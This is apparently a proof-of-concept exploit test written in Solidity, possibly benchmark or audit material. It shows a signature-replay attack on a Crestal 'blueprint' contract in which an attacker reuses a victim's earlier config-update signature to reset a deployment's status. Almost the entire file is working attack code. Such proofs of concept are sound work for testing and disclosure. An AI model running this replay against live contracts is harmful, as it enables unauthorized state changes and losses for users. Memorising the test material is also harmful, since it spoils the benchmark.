// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L06_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    address internal worker;
    bytes32 internal reqId;
    string internal constant CFG = "config_v1";
    string internal constant SERVER = "app.crestal.network";

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
    }

    function _aliceCreatesAgent() private {
        worker = workerAddress;
        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(
            projectId, "proposal", worker, "server", address(mockToken)
        );
    }

    function _workerSubmitsProof(string memory proof) private {
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, reqId, proof);
    }

    function _aliceSigns() private view returns (bytes memory sig) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CFG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _aliceFirstUpdate(bytes memory sig) private {
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqId, CFG, sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        _attacker(bob);
        _victim(alice);
        _protocol(address(blueprint));

        _setupPayment();
        _aliceCreatesAgent();
        _workerSubmitsProof("proof1");

        bytes memory sig = _aliceSigns();
        _aliceFirstUpdate(sig);
        _workerSubmitsProof("proof2");

        bytes memory data = abi.encodeWithSignature(
            "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
            address(mockToken), projectId, reqId, CFG, sig
        );
        vm.prank(bob);
        bool ok = _bypass("replayOldConfigUpdate", address(blueprint), data);
        assertTrue(ok, "replay failed");

        (bool success, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", reqId)
        );
        require(success, "status query failed");
        (uint8 st, ) = abi.decode(ret, (uint8, address));
        assertEq(st, 2, "status not reset to Pickup");
    }
}
